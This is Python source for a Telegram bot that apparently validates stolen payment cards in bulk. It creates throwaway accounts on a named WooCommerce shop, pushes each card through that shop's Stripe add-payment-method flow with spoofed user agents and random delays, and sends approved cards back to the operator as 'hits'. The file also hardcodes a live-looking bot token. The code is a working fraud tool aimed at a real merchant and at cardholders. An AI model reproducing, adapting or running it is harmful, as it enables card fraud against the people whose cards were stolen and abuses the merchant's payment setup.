import telebot
import requests
import re
import time
import datetime
import random
import os
import threading
from concurrent.futures import ThreadPoolExecutor
from user_agent import generate_user_agent
import faker

# --- CONFIGURATION ---
# Replace with your actual bot token
BOT_TOKEN = "8761455933:AAGXTAEyFjHozeZQN0lAfsZp8eo-aYcxPCw"
bot = telebot.TeleBot(BOT_TOKEN)

# --- ORIGINAL LOGIC FROM auth.py ---
def st_1_auth(card):
    def ssid():
        abc = 'qwertyuiopasdfghjklzxcvbnm1234567890'
        g1 = ''.join(random.choices(abc, k=8))
        g2 = ''.join(random.choices(abc, k=4))
        g3 = ''.join(random.choices(abc, k=4))
        g4 = ''.join(random.choices(abc, k=4))
        g5 = ''.join(random.choices(abc, k=18))
        return f"{g1}-{g2}-{g3}-{g4}-{g5}"

    def cliend_somthing():
        abc = 'qwertyuiopasdfghjklzxcvbnm1234567890'
        g1 = ''.join(random.choices(abc, k=8))
        g2 = ''.join(random.choices(abc, k=4))
        g3 = ''.join(random.choices(abc, k=4))
        g4 = ''.join(random.choices(abc, k=4))
        g5 = ''.join(random.choices(abc, k=12))
        return f"{g1}-{g2}-{g3}-{g4}-{g5}"

    user_ag = generate_user_agent()
    session = requests.session()
    guid = ssid()
    muid = ssid()
    sid = ssid()
    client_element = cliend_somthing()

    try:
        card_parts = card.strip().split("|")
        card_num = card_parts[0]
        card_mm = card_parts[1]
        card_yy = card_parts[2]
        card_cvv = card_parts[3]
    except IndexError:
        return "Invalid Card Format"

    if int(card_yy) > 2000:
        card_yy = str(int(card_yy) - 2000)
    
    # Minimal check for year as per original code
    # if int(card_yy) < 24: return "Invalid Date"

    headers = {
        'User-Agent': user_ag,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'none',
        'Sec-Fetch-User': '?1',
        'Priority': 'u=0, i',
    }

    try:
        response = session.get('https://uchangellc.com/my-account/add-payment-method/', headers=headers, timeout=15)
        regester_nouce = re.findall('name="woocommerce-register-nonce" value="(.*?)"', response.text)[0]
        pk = re.findall('"key":"(.*?)"', response.text)[0]
    except Exception:
        return "Failed to capture initial nonces"

    time.sleep(random.uniform(1.0, 3.0))

    headers = {
        'User-Agent': user_ag,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://uchangellc.com',
        'Connection': 'keep-alive',
        'Referer': 'https://uchangellc.com/my-account/add-payment-method/',
        'Upgrade-Insecure-Requests': '1',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'same-origin',
        'Sec-Fetch-User': '?1',
        'Priority': 'u=0, i',
    }

    data = {
        'email': faker.Faker().email(domain="gmail.com"),
        'wc_order_attribution_source_type': 'typein',
        'wc_order_attribution_referrer': '(none)',
        'wc_order_attribution_utm_campaign': '(none)',
        'wc_order_attribution_utm_source': '(direct)',
        'wc_order_attribution_utm_medium': '(none)',
        'wc_order_attribution_utm_content': '(none)',
        'wc_order_attribution_utm_id': '(none)',
        'wc_order_attribution_utm_term': '(none)',
        'wc_order_attribution_utm_source_platform': '(none)',
        'wc_order_attribution_utm_creative_format': '(none)',
        'wc_order_attribution_utm_marketing_tactic': '(none)',
        'wc_order_attribution_session_entry': 'https://uchangellc.com/my-account/add-payment-method/',
        'wc_order_attribution_session_start_time': f' {datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")}',
        'wc_order_attribution_session_pages': '2',
        'wc_order_attribution_session_count': '1',
        'wc_order_attribution_user_agent': user_ag,
        'woocommerce-register-nonce': regester_nouce,
        '_wp_http_referer': '/my-account/add-payment-method/',
        'register': 'Register',
    }

    try:
        response = session.post('https://uchangellc.com/my-account/add-payment-method/', headers=headers, data=data, timeout=15)
        ajax_nonce = re.findall('"createAndConfirmSetupIntentNonce":"(.*?)"', response.text)[0]
    except Exception:
        return "Failed to capture Ajax Nonce"

    time.sleep(random.uniform(1.0, 3.0))

    headers_stripe = {
        'User-Agent': user_ag,
        'Accept': 'application/json',
        'Accept-Language': 'en-US,en;q=0.5',
        'Referer': 'https://js.stripe.com/',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://js.stripe.com',
        'Connection': 'keep-alive',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-site',
        'Priority': 'u=4',
    }

    data_stripe = f'type=card&card[number]={card_num}&card[cvc]={card_cvv}&card[exp_year]={card_yy}&card[exp_month]={card_mm}&allow_redisplay=unspecified&billing_details[address][postal_code]=11081&billing_details[address][country]=US&payment_user_agent=stripe.js%2Fc1fbe29896%3B+stripe-js-v3%2Fc1fbe29896%3B+payment-element%3B+deferred-intent&referrer=https%3A%2F%2Fuchangellc.com&time_on_page=533472&client_attribution_metadata[client_session_id]={client_element}&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=payment-element&client_attribution_metadata[merchant_integration_version]=2021&client_attribution_metadata[payment_intent_creation_flow]=deferred&client_attribution_metadata[payment_method_selection_flow]=merchant_specified&client_attribution_metadata[elements_session_config_id]={client_element}&client_attribution_metadata[merchant_integration_additional_elements][0]=payment&guid={guid}&muid={muid}&sid={sid}&key={pk}&_stripe_version=2024-06-20'

    try:
        response = session.post('https://api.stripe.com/v1/payment_methods', headers=headers_stripe, data=data_stripe, timeout=15)
        pm = response.json()['id']
    except Exception:
        try:
            return f"Stripe Error: {response.json()['error']['message']}"
        except Exception:
            return "Unknown Stripe Error"

    time.sleep(random.uniform(1.0, 3.0))

    headers_confirm = {
        'User-Agent': user_ag,
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.5',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest',
        'Origin': 'https://uchangellc.com',
        'Connection': 'keep-alive',
        'Referer': 'https://uchangellc.com/my-account/add-payment-method/',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
    }

    params = {'wc-ajax': 'wc_stripe_create_and_confirm_setup_intent'}
    data_confirm = {
        'action': 'create_and_confirm_setup_intent',
        'wc-stripe-payment-method': pm,
        'wc-stripe-payment-type': 'card',
        '_ajax_nonce': ajax_nonce,
    }

    try:
        response = session.post('https://uchangellc.com/', params=params, headers=headers_confirm, data=data_confirm, timeout=15)
        res_json = response.json()
        status = res_json.get("success", False)
        msg = res_json.get("data", {}).get("message")
        if not msg:
            msg = res_json.get("data", {}).get("error", {}).get("message", "No message")
        
        # Format based on requirement
        if status:
            return f"Approved | {msg}"
        else:
            return f"Declined | {msg}"
    except Exception:
        return f"Error parsing response"

# --- HELPER FUNCTIONS ---
def format_chk_response(card, response_text, elapsed):
    return f"""꒰ @MRxHITTER ꒱  —  𝗦𝘁𝗿𝗶𝗽𝗲

꒰ 💰 ꒱  𝗖𝗮𝗿𝗱
   ▸  num  · {card}
   ▸  gate · 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝗨𝗧𝗛 0$
   ▸  resp · {response_text}

🔄  {elapsed:.2f}s"""

# --- BOT HANDLERS ---

@bot.message_handler(commands=['start'])
def send_welcome(message):
    bot.reply_to(message, "Welcome! Send /chk <card> or reply to a .txt file with /mass to start checking.")

@bot.message_handler(commands=['chk'])
def chk_handler(message):
    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "Please provide a card in format: /chk card|mm|yy|cvv")
        return

    card = args[1]
    start_time = time.time()
    result = st_1_auth(card)
    elapsed = time.time() - start_time
    
    formatted = format_chk_response(card, result, elapsed)
    bot.reply_to(message, formatted)

@bot.message_handler(commands=['mass'])
def mass_handler(message):
    if not message.reply_to_message or not message.reply_to_message.document:
        bot.reply_to(message, "Please reply to a .txt document with /mass.")
        return

    doc = message.reply_to_message.document
    if not doc.file_name.endswith('.txt'):
        bot.reply_to(message, "Please provide a .txt file.")
        return

    file_info = bot.get_file(doc.file_id)
    downloaded_file = bot.download_file(file_info.file_path)
    
    content = downloaded_file.decode('utf-8')
    cards = [line.strip() for line in content.splitlines() if line.strip()]
    
    if not cards:
        bot.reply_to(message, "The file is empty.")
        return

    total_cards = len(cards)
    bot.reply_to(message, f"Starting mass check for {total_cards} cards in batches of 10...")

    results = []
    hits = []
    
    count_hit = 0
    count_dead = 0
    count_error = 0
    
    start_time_mass = time.time()

    def process_card(card):
        nonlocal count_hit, count_dead, count_error
        card_start = time.time()
        res = st_1_auth(card)
        card_elapsed = time.time() - card_start
        
        if "Approved" in res:
            count_hit += 1
            hits.append(card)
            # Send approved card immediately
            bot.send_message(message.chat.id, format_chk_response(card, res, card_elapsed))
        elif "Declined" in res:
            count_dead += 1
        else:
            count_error += 1
        
        return res

    # Process in batches of 10
    for i in range(0, total_cards, 10):
        batch = cards[i:i+10]
        with ThreadPoolExecutor(max_workers=10) as executor:
            executor.map(process_card, batch)
        
        # Update progress
        checked = min(i + 10, total_cards)
        bot.send_message(message.chat.id, f"Progress: {checked}/{total_cards} cards checked.")

    end_time_mass = time.time()
    elapsed_mass = end_time_mass - start_time_mass
    hit_rate = (count_hit / total_cards) * 100 if total_cards > 0 else 0

    summary = f"""꒰ ⚡️ ꒱   𝗦𝗧𝗥𝗜𝗣𝗘 𝗠𝗔𝗦𝗦  —  𝗖𝗼𝗺𝗽𝗹𝗲𝘁𝗲

꒰ 🔄 ꒱   𝗦𝘂𝗺𝗺𝗮𝗿𝘆  ⤵
   ▸   𝗰𝗮𝗿𝗱𝘀    · {total_cards}/{total_cards}
   ▸   𝗲𝗹𝗮𝗽𝘀𝗲𝗱  · {int(elapsed_mass)}s
   ▸   𝗵𝗶𝘁 𝗿𝗮𝘁𝗲 · {hit_rate:.1f}%

꒰ 📰 ꒱   𝗛𝗶𝘁 𝗖𝗼𝘂𝗻𝘁  ⤵
   ▸   💰 𝗖𝗵𝗮𝗿𝗴𝗲𝗱  · {count_hit}
   ▸   ❌ 𝗗𝗘𝗔𝗗     · {count_dead}
   ▸   ⛔️ 𝗘𝗿𝗿𝗼𝗿    · {count_error}"""

    bot.send_message(message.chat.id, summary)

    if hits:
        with open("hits.txt", "w") as f:
            f.write("\n".join(hits))
        with open("hits.txt", "rb") as f:
            bot.send_document(message.chat.id, f, caption="Approved cards")
        os.remove("hits.txt")

if __name__ == "__main__":
    print("Bot is running...")
    bot.infinity_polling()
